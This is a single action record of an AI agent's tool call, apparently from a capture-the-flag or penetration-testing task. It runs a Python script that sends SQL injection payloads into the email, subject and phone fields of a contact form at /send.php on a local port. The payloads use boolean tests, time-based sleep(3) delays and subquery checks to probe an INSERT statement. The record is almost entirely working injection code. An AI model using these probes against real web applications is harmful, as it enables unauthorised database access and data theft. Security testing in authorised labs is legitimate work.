# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0,1","command":"python3 - \u003c\u003c'PY'\nimport http.client, urllib.parse\n\ndef post(fields):\n    body=urllib.parse.urlencode(fields)\n    c=http.client.HTTPConnection('127.0.0.1',32867,timeout=20)\n    c.request('POST','/send.php',body,{'Content-Type':'application/x-www-form-urlencoded'})\n    r=c.getresponse(); b=r.read().decode(errors='replace'); c.close()\n    return r.status, ('Contact sent successfully' in b), len(b)\n\nbase={'email':'a@b.com','fullname':'test','phone':'123','subject':'t'}\n# 换字段试 INSERT 布尔通道（email/subject/phone）\nfor f in ['email','subject','phone']:\n    for p in [\"x' and 1=1-- \", \"x' and 1=2-- \", \"x' and sleep(3)-- \", \"x' and (SELECT 1)=1-- \", \"x' and (SELECT 1)=2-- \"]:\n        d=dict(base); d[f]=p\n        print(f, repr(p[:30]), post(d))\nPY"},"identifier":"other_fields_bool"}
```

